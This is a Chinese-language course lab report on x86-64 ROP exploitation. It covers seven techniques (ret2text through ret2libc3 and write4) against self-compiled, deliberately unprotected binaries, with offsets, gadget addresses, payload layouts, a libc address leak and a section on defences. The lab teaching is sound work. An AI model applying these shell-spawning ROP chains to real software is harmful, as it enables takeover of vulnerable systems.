# 《软件与系统安全》实验 2A：ROP 利用实验报告

姓名：____________　学号：____________　提交日期：2026-12-____

仓库地址：https://github.com/YXXXinn/task2_ROP

## 摘要

本实验在 x86-64 Linux 环境下复现了 6 种课堂 ROP 技术（ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3），并将 CTF-wiki 的 write432 题适配为 64 位版本 write4。所有目标均为自编译 ELF：关闭 PIE、开启 NX、无栈保护（canary），与课堂 32 位版本相比保持相同的保护配置，以隔离"架构差异"这一单一变量。7 个 exploit 均通过 pwntools 实现并取得 shell，逐题用 GDB 确认了控制流。报告第 5 节说明 32 位版本到 64 位版本的适配点（寄存器传参、`syscall` ABI、16 字节栈对齐、write4 的 8 字节写入），第 6 节给出 7 种技术的对比。

## 1 实验目的与任务

1. 理解栈溢出与 ROP 的基本原理：在 NX、ASLR、无 PIE 等保护组合下，通过覆盖返回地址串联已有代码片段（gadget）达成任意代码执行。
2. 掌握 x86-64 SysV 调用约定下的参数布置与栈对齐要求。
3. 复现 6 道课堂题，完成 1 道 CTF-wiki 中级 ROP 题。
4. 记录每题的偏移、地址、payload 布局与运行结果，形成可复现的代码仓库。

## 2 实验环境

### 2.1 软硬件环境

| 项 | 值 |
| --- | --- |
| OS | CentOS Linux 7（内核 5.10，x86_64） |
| GCC | 4.8.5 |
| glibc | 2.17（`/lib64/libc.so.6`） |
| GDB | 7.6.1 |
| Python | 3.9.18（仓库虚拟环境 `.venv`） |
| pwntools | 4.12.0 |
| ROPgadget | 7.4 |
| capstone | 5.0.1 |

实验全程使用仓库内虚拟环境 `/ssd3/yuxinxin/MODELS/task2/task2_ROP/.venv`，不修改系统 Python。

### 2.2 编译与保护配置

统一编译参数（GCC 4.8.5 无 `-no-pie`，使用 `-fno-pie`）：

```make
CFLAGS := -O0 -fno-stack-protector -fno-pie
```

7 个目标的保护配置与校验和（`sha256sum`）如下，全部一致：**Partial RELRO、No canary、NX enabled、No PIE**。这一组合允许我们直接使用固定地址（`0x400xxx` 代码段、`0x601xxx` 数据段），同时阻止栈上代码执行，正是课堂 ROP 题的标准前提。

| 目标 | RELRO | Canary | NX | PIE | SHA-256 |
| --- | --- | --- | --- | --- | --- |
| ret2text/target | Partial | 无 | 开 | 关 | `a69bbde1…ffe45029` |
| ret2shellcode/target | Partial | 无 | 开 | 关 | `ebeb6af5…447dd9fb` |
| ret2syscall/target | Partial | 无 | 开 | 关 | `2046225a…bb479084` |
| ret2libc1/target | Partial | 无 | 开 | 关 | `00908fdc…690e1af5` |
| ret2libc2/target | Partial | 无 | 开 | 关 | `97d50b42…1d9b1192` |
| ret2libc3/target | Partial | 无 | 开 | 关 | `775fbe11…00c7e188` |
| ctfwiki_write432/target | Partial | 无 | 开 | 关 | `5c850531…21326ba4` |

完整校验和见仓库；上表截断仅作区分。

> **【需本人操作 + 截图】** 在终端执行一次批量 checksec 并截图，保存为 `images/checksec.png`：
>
> ```bash
> cd /ssd3/yuxinxin/MODELS/task2/task2_ROP
> for d in ret2text ret2shellcode ret2syscall ret2libc1 ret2libc2 ret2libc3 ctfwiki_write432; do
>   echo "== $d =="; file src/$d/target
> done
> ```

![checksec 与 file 输出](images/checksec.png)

### 2.3 工具链问题与处理

本环境中 pwntools 4.12.0 解析 PLT 表时，其依赖的 unicorn 引擎报 `Invalid argument (UC_ERR_ARG)`，`ELF.plt` 无法填充；`ROP.find_gadget()` 在本环境的结果也不稳定。为此新增共享模块 `src/common/gadgets.py`：

- `plt_addr(binary, name)`：解析 `objdump -d` 输出，定位 `<name@plt>:` 的地址；
- `find_gadgets(binary, required)`：调用 ROPgadget CLI（`--only pop|ret|syscall|mov|int`）并做规范化匹配；
- `ret_gadget(binary)`：寻找裸 `ret`，用于 16 字节栈对齐。

需要 gadget 的 5 道题（ret2syscall、ret2libc1/2/3、write4）在各自目录提供 `gadgets.c`，以 `__asm__` 内联汇编生成 gadget 函数 `useful_gadgets()`，编译进 `.text`，地址随二进制固定。

自动化回归验证不使用交互式终端：测试驱动替换 `pwnlib.tubes.tube.tube.interactive`，向进程发送 `id; exit`，以 `uid=` 输出作为取得 shell 的证据。7 道题均输出 `uid=636598(yuxin21)`。

## 3 实验原理

### 3.1 栈帧与控制流劫持

`gets` 不做边界检查，输入长度超过缓冲区时自低地址向高地址连续覆盖栈：缓冲区 → 保存的 rbp → 返回地址。函数以 `leave; ret`（等价于 `mov rsp,rbp; pop rbp; ret`）返回时，`ret` 弹出被覆盖的返回地址并跳转，从而把控制流转移到攻击者指定的地址。偏移的确定依据反汇编中缓冲区相对 rbp 的位置：偏移 = 缓冲区大小 + 8（保存的 rbp 宽度）。

### 3.2 x86-64 SysV 调用约定

- 前 6 个整型参数依次放入 `rdi、rsi、rdx、rcx、r8、r9`，本实验只用到前三个；
- 系统调用号放入 `rax`，参数同上，用 `syscall` 指令陷入内核；
- **栈对齐**：`call` 指令压入 8 字节返回地址，故函数入口处 `rsp ≡ 8 (mod 16)`。glibc 2.17 的 `system()` 内部使用 `movaps` 等基于 16 字节对齐的 SSE 指令，若入口 `rsp ≡ 0 (mod 16)` 会在对齐访问处触发 SIGSEGV。经 `ret` 进入函数时不会自动满足该约定，因此 ret2libc 系列在调用点前插入一个裸 `ret` gadget，使 `rsp` 从 ≡0 变为 ≡8。

### 3.3 PLT 与 GOT

- 未开启 Full RELRO 时，延迟绑定机制保留：`foo@plt` 是跳板，第一次调用经 `foo@got` 解析真实地址并回填；此后 `foo@got` 存放 libc 中的实际地址。
- ret2libc1/2 直接调用 `system@plt`；ret2libc3 调用 `puts@plt` 打印 `puts@got` 的内容（即 libc 中 `puts` 的运行时地址），减去 libc 内符号偏移得到 libc 基址，再加 `system` 与 `/bin/sh` 的偏移，构造第二阶段。

## 4 题目实现

每题目录结构统一：`target.c`、`gadgets.c`（如需）、`Makefile`、`exploit.py`、`VERIFICATION.md`。

### 4.1 ret2text

**条件**：`main` 中 `char s[0x6c]` 经 `gets` 读入；`secure()` 内部调用 `system("/bin/sh")`。

**关键地址**：`main` @ `0x4005c2`，`secure` @ `0x4005ad`，`system@plt` @ `0x400480`。反汇编：`sub $0x70,%rsp`、`lea -0x70(%rbp),%rax`，即缓冲区位于 `rbp-0x70`，保存的 rbp 位于偏移 0x70，返回地址位于偏移 0x78。

**偏移与机制（0x70）**：payload 为 `0x70 字节填充 + 8 字节 0x4005ad`，地址恰好写入保存的 rbp 槽。`gets` 在 payload 末尾追加的 `\x00` 截断返回地址最低字节：原返回地址 `libc+0x22365`（`__libc_start_main` 调用 `main` 处）变为 `libc+0x22300`。

`main` 末尾 `leave; ret` 后：`ret` 跳到 `libc+0x22300`（`and $0x14,%al` 的指令边界内），指令流在 `__libc_start_main` 的退出路径中前进；由于覆盖后的 `rbp = 0x4005ad` 非零，在 `libc+0x2234b` 处 `test %rbp,%rbp` 不跳转，执行到 `libc+0x22363` 的 `callq *%rbp`，以**真正的 call 语义**调用 `secure`。此时 `rsp ≡ 8 (mod 16)`，`system()` 正常执行，取得 shell。

该路径确定性成立：ASLR 只随机化 libc 基址的高位页，低 12 位不变，`libc+0x22365` 截断后恒为 `libc+0x22300`。GDB 实测：`secure` 入口 `rsp = 0x7fffffffd898`，`[rsp] = 0x00007ffff7a30365`（`callq *%rbp` 压入的返回地址）。

**失败尝试**：按 32 位教科书的"返回地址偏移 0x78"直接覆盖时，`ret` 进入 `secure` 后 `rsp ≡ 0 (mod 16)`，`system()` 内部 `movaps` 触发 SIGSEGV（GDB 实测 `system@plt` 入口 `rsp = 0x7fffffffd890`）。这验证了栈对齐约定在本环境是硬约束。

> **【需本人操作 + 截图】** 本地终端运行并交互截图（保存为 `images/ret2text_shell.png`）：
>
> ```bash
> cd /ssd3/yuxinxin/MODELS/task2/task2_ROP
> .venv/bin/python src/ret2text/exploit.py src/ret2text/target
> # 出现 shell 后输入：
> id
> exit
> ```

![ret2text 取得 shell](images/ret2text_shell.png)

### 4.2 ret2shellcode

**条件**：NX 开启，栈不可执行。`main` 先 `mmap(NULL, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)` 申请 RWX 页并打印 `buf2: 0x...`，然后 `gets(s)`（`s[0x60]`），再 `strncpy(mmap_buf, s, 0xff)`。

**思路**：payload = `shellcode + NOP 填充至 0x68 + buf2 运行时地址`。返回地址被覆盖为 `buf2`，`strncpy` 已把栈上内容复制到 RWX 页，`main` 返回后跳转 `buf2` 执行。

**偏移**：`0x60 + 8 = 0x68`。shellcode 由 `asm(shellcraft.sh())` 按 amd64 生成（约 48 字节，小于 0x68）。`buf2` 地址在启动时打印，脚本用 `recvuntil(b"buf2: ")` 解析——ASLR 下不能使用静态地址。

**修正**：早期验证版本把 shellcode 放在 `.bss`，该段不可执行，跳转后 SIGSEGV；最终目标改用 `mmap` RWX 页，与真实 ret2shellcode 场景一致。

> **【需本人操作 + 截图】** 保存为 `images/ret2shellcode_shell.png`，命令同上，目录替换为 `src/ret2shellcode`。

![ret2shellcode 取得 shell](images/ret2shellcode_shell.png)

### 4.3 ret2syscall

**条件**：`gets(s)`（`s[0x60]`）；目标 ELF `.data` 中有 `/bin/sh`；无可用 `system`。

**64 位 ABI**：`rax = 59`（execve），`rdi` = filename，`rsi` = argv，`rdx` = envp，`syscall` 陷入内核。32 位课堂版为 `eax=11`、`ebx/ecx/edx`、`int 0x80`。

**gadget**（`gadgets.c` 提供，脚本自动搜索）：

| gadget | 地址 | 反汇编 |
| --- | --- | --- |
| `pop rax ; ret` | `0x400584` | `mov %esp,%ebp; pop %rax; ret` |
| `pop rdi ; ret` | `0x400588` | `pop %rdi; ret` |
| `pop rsi ; ret` | `0x40058a` | `pop %rsi; ret` |
| `pop rdx ; ret` | `0x40058c` | `pop %rdx; ret` |
| `syscall` | `0x40058e` | `syscall; pop %rbp; ret` |

`/bin/sh` @ `0x601034`。rax gadget 的 `mov %esp,%ebp` 只影响 `rbp`，在 execve 成功后无影响。

**payload**：

```text
padding(0x68)
+ pop rax; ret + 59
+ pop rdi; ret + 0x601034
+ pop rsi; ret + 0
+ pop rdx; ret + 0
+ syscall
```

> **【需本人操作 + 截图】** 保存为 `images/ret2syscall_shell.png`。

![ret2syscall 取得 shell](images/ret2syscall_shell.png)

### 4.4 ret2libc1

**条件**：`gets(s)`；`.data` 中有 `/bin/sh`（`0x60103c`）；程序引用 `system`（PLT @ `0x400480`）。`secure()` 存在但调用 `system("echo not-shell")`，不能直接利用。

**64 位适配**：32 位版把参数放在 `system` 的返回地址之后（`[esp+4]`）；64 位改用 `pop rdi; ret` 传参。`system` 入口需 `rsp ≡ 8 (mod 16)`，链中插入裸 `ret`（`0x400288`）对齐。

**payload**：

```text
padding(0x68)
+ pop rdi; ret (0x4005e9) + /bin/sh (0x60103c)
+ ret (0x400288)          # 栈对齐
+ system (0x400480) + 0   # 返回地址无实际意义
```

> **【需本人操作 + 截图】** 保存为 `images/ret2libc1_shell.png`。

![ret2libc1 取得 shell](images/ret2libc1_shell.png)

### 4.5 ret2libc2

**条件**：`gets(s)`；有可写全局数组 `writable`（`0x601060`），**没有** `/bin/sh`；引用 `gets` 与 `system`（PLT）。

**思路（两段式）**：第一段 `gets(writable)` 把 `"/bin/sh\x00"` 写入可写段；第二段 `system(writable)`。两段都经 `pop rdi; ret`（`0x4005e9`）传参，调用前各插入裸 `ret`（`0x400451`）对齐。

**payload**：

```text
padding(0x68)
+ pop rdi; ret + writable (0x601060) + ret + gets (0x4004a0)
# 第二行输入 /bin/sh\x00，被 gets 写入 writable
+ pop rdi; ret + writable + ret + system (0x400480) + 0
```

> **【需本人操作 + 截图】** 保存为 `images/ret2libc2_shell.png`。

![ret2libc2 取得 shell](images/ret2libc2_shell.png)

### 4.6 ret2libc3

**条件**：`gets(s)`；只引用 `puts`（PLT @ `0x400430`）；无 `system`、无 `/bin/sh`。

**思路**：第一段 `puts(puts@got)` 打印 libc 中 `puts` 的实际地址，返回 `_start`（`0x400470`）重启程序；脚本解析泄漏值，`libc_base = leaked - 0x70530`（本机 glibc 2.17 的 `puts` 偏移），随后 `system = base + 0x43140`、`binsh = base + 0x186f89`，第二段 `system("/bin/sh")`。`pop rdi; ret` @ `0x400584`，对齐 `ret` @ `0x400419`。

**一次实际运行**：`leaked puts=0x7f88f5431530` → `libc_base=0x7f88f53c1000` → `system=0x7f88f5404140`、`binsh=0x7f88f5547f89`，进入 shell。

> **【需本人操作 + 截图】** 保存为 `images/ret2libc3_shell.png`（建议连日志一起截，能看到泄漏计算过程）。

![ret2libc3 取得 shell](images/ret2libc3_shell.png)

### 4.7 CTF-wiki write432 → write4（64 位）

**原题**：x86 medium `write432`，用 `pop ecx; pop edx; ret` + `mov [ecx], edx; ret` 分两次把 `/bin/sh` 写入可写段，`int 0x80` 执行 execve。

**64 位适配**：`mov qword ptr [rdi], rsi; ret` 一次写入 8 字节，`rsi = 0x0068732f6e69622f`（`"/bin/sh\0"` 小端），写入全局数组 `data`（`0x601060`），然后 `rax=59`、`rdi=data`、`rsi=0`、`rdx=0`、`syscall`。

| gadget | 地址 |
| --- | --- |
| `pop rax ; ret` | `0x400584` |
| `pop rdi ; ret` | `0x400588` |
| `pop rsi ; ret` | `0x40058a` |
| `pop rdx ; ret` | `0x40058c` |
| `mov qword ptr [rdi], rsi ; ret` | `0x40058e` |
| `syscall` | `0x400592` |

**payload**：

```text
padding(0x68)
+ pop rdi; ret + data + pop rsi; ret + 0x0068732f6e69622f + mov [rdi],rsi; ret
+ pop rax; ret + 59
+ pop rdi; ret + data
+ pop rsi; ret + 0
+ pop rdx; ret + 0
+ syscall
```

> **【需本人操作 + 截图】** 保存为 `images/write4_shell.png`。

![write4 取得 shell](images/write4_shell.png)

## 5 32 位课堂版与 64 位实现的差异

| 维度 | 32 位课堂版 | 本实验 64 位实现 |
| --- | --- | --- |
| 参数传递 | 栈（`[esp+4]` 起） | 寄存器 `rdi/rsi/rdx`，需 `pop rdi; ret` 等 gadget |
| 返回地址宽度 | 4 字节 | 8 字节；保存的 rbp 也是 8 字节 |
| 系统调用 | `int 0x80`，`eax=11`，`ebx/ecx/edx` | `syscall`，`rax=59`，`rdi/rsi/rdx` |
| 栈对齐 | 通常不构成硬约束 | `system` 等 glibc 函数要求入口 `rsp ≡ 8 (mod 16)`，需裸 `ret` 对齐 |
| ret2text 偏移 | 0x6c+4=0x70 覆盖返回地址 | 0x70 覆盖保存 rbp；利用 `gets` 的 NUL 截断 + `__libc_start_main` 的 `callq *%rbp` 以 call 语义进入 `secure` |
| write432 → write4 | `mov [ecx], edx` 每次 4 字节 | `mov [rdi], rsi` 每次 8 字节 |
| shellcode | 32 位指令集 | amd64 shellcode，长度不同 |

## 6 技术对比

| 技术 | 前提 | 关键操作 | 局限 |
| --- | --- | --- | --- |
| ret2text | 程序内有目标函数或后门代码 | 直接覆盖返回地址/保存 rbp | 目标代码必须已存在；本例依赖 libc 调用 gadget 与栈对齐，机制间接 |
| ret2shellcode | 存在可执行且可写的内存（RWX） | 写入并跳转 shellcode | 需要 RWX 页；NX + 现代 mmap 策略下少见 |
| ret2syscall | 有足够 gadget 拼出系统调用 | 设置 rax/rdi/rsi/rdx 后 `syscall` | 只能用纯系统调用，不能复用 libc 函数 |
| ret2libc1 | 有 `system@plt` 与现成 `/bin/sh` | `pop rdi` + `system` | 依赖程序恰好引用 system 与字符串 |
| ret2libc2 | 有 `system@plt`，无字符串 | 先用 `gets` 写入字符串再调用 | 需要可写地址与 `gets` gadget，两段依赖输入时序 |
| ret2libc3 | 无 system PLT，有 libc | 泄漏 `puts@got` 计算基址再 system | 需要 libc 版本匹配；ASLR 下必须每次泄漏 |
| write4 | 无可写字符串且无 system | `mov [mem], reg` 写入字符串 + execve | 需要可写数据段与写内存 gadget；长度受 gadget 位宽约束 |

方法论总结：

1. 先 `checksec` 确定可用攻击面，再反汇编确定偏移，最后才构造 payload；偏移必须与编译器实际生成的栈帧一致，不能照抄源码中的数组长度。
2. 控制流正确但 glibc 崩溃时，优先检查 16 字节栈对齐。
3. 地址随 ASLR 变化的量必须在运行时泄漏，静态分析只能提供偏移。
4. gadget 缺失时，可在源程序中引入 gadget 函数（本实验 `gadgets.c`），或从 libc/crt 中寻找等价序列（如 `ret2csu`）。

## 7 防御措施

- **NX/DEP**：阻止栈与堆上代码执行，使 ret2shellcode 只能在显式 RWX 页上进行；本实验中需 `mmap` 主动申请 RWX 页。
- **ASLR**：随机化 libc、栈、mmap 基址，迫使攻击者先泄漏地址（ret2libc3）或依赖程序内固定 gadget（非 PIE 下代码段地址固定）。
- **PIE**：随机化程序自身代码段，消除固定的 gadget/PLT 地址，使上述多数技术失效。
- **栈保护（canary）**：在返回地址前放置随机 cookie，溢出时检测到破坏即终止进程；本实验目标未开启，开启后需先泄漏 canary。
- **Full RELRO**：将 GOT 设为只读，阻止 GOT 覆写型攻击，并降低 ret2libc3 式延迟绑定泄漏的价值（仍可通过其它方式泄漏）。
- **控制流保护（CET/CFI）**：限制间接跳转目标，增加 ROP 链构造难度；本实验未启用。

## 8 需要本人完成的操作与截图清单

以下操作需要本人在有图形界面的终端中执行并截图；截图请放入仓库 `images/` 目录，文件名按表填写，本报告对应章节已留好引用位置。

| 编号 | 操作 | 命令/步骤 | 截图文件 | 用途 |
| --- | --- | --- | --- | --- |
| 1 | 运行 ret2text 并进入 shell | 见 4.1 命令，输入 `id` | `images/ret2text_shell.png` | 证明交互 shell |
| 2 | 运行 ret2shellcode | 同上，目录替换 | `images/ret2shellcode_shell.png` | 运行结果 |
| 3 | 运行 ret2syscall | 同上 | `images/ret2syscall_shell.png` | 运行结果 |
| 4 | 运行 ret2libc1 | 同上 | `images/ret2libc1_shell.png` | 运行结果 |
| 5 | 运行 ret2libc2 | 同上 | `images/ret2libc2_shell.png` | 运行结果 |
| 6 | 运行 ret2libc3 | 同上，保留泄漏日志 | `images/ret2libc3_shell.png` | 泄漏计算过程 |
| 7 | 运行 write4 | 同上 | `images/write4_shell.png` | 运行结果 |
| 8 | 批量 checksec/file | 见 2.2 命令 | `images/checksec.png` | 保护配置 |
| 9 | GDB 验证 ret2text 控制流 | `gdb -q src/ret2text/target`，`b *0x4005ad` 后运行脚本或手工输入 payload | `images/ret2text_gdb.png` | 断点命中 `secure` |
| 10 | GitHub 仓库公开页面 | 浏览器打开仓库地址，截 commit 历史 | `images/github_repo.png` | 代码提交记录 |
| 11 | 课程网站提交成功页 | 提交 ZIP 后截图 | `images/submission.png` | 提交凭证 |

另需本人完成：

1. **演示视频**：录制 7 题 exploit 运行与至少 1 次 GDB 调试过程，命名 `姓名_学号_ex2A_play.mp4`，放入 `demo/`。建议用系统录屏或 OBS；终端录制可先 `asciinema rec demo/ex2A.cast`，再导出视频。
2. **报告信息填写**：本报告首页姓名、学号、提交日期。
3. **打包与提交**：ZIP 命名 `姓名_学号_EX2A.zip`，包含 `src/`、`REPORT.md`、`images/`、`demo/`，不含 `.venv/`、`.git/`、`target` 二进制；提交截止 **2026-12-10 23:55**。

## 9 结论

本实验在 x86-64 环境下完成了 6 道课堂题与 1 道 CTF-wiki 题。核心结论：

1. ROP 的前提是"控制返回地址 + 可复用的代码片段"；在 NX + 无 PIE + 无 canary 的配置下，可利用性主要取决于 gadget 是否齐全与地址是否可泄漏。
2. 64 位实现的关键差异是寄存器传参、`syscall` ABI 与 16 字节栈对齐；其中栈对齐是被课堂 32 位版本忽略、但在 x86-64 上必须显式处理的问题。
3. ret2text 一题在 64 位下出现了教科书偏移"失效"的现象，根因是偏移 0x70 落在了保存的 rbp 槽；利用 `gets` 的 NUL 截断与 `__libc_start_main` 的 `callq *%rbp`，控制流以 call 语义进入目标函数，反而满足了对齐约定。该现象说明：偏移与栈布局必须由反汇编和 GDB 实测确定，而非套用固定数值。
4. 从防御角度，PIE + ASLR + canary + Full RELRO 的组合可显著提高上述技术的利用门槛；本实验的保护配置刻意保留"可复现性"，用于教学演示。

## 附录 A 复现步骤

```bash
cd /ssd3/yuxinxin/MODELS/task2/task2_ROP
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt

# 任选一题
make -C src/ret2text clean all
.venv/bin/python src/ret2text/exploit.py src/ret2text/target
```

## 附录 B 自动化回归方法

交互式 `interactive()` 无法在无终端环境下用于回归。测试驱动替换 tube 的 `interactive`，向 shell 注入 `id; exit`：

```python
import pwnlib.tubes.tube
def fake(self, *a, **k):
    self.sendline(b"id; exit")
    print(self.recvall(timeout=3).decode(errors="replace"))
pwnlib.tubes.tube.tube.interactive = fake
```

7 题输出均为 `uid=636598(yuxin21) gid=100000(DOORGOD) groups=100000(DOORGOD),1007(docker)`。
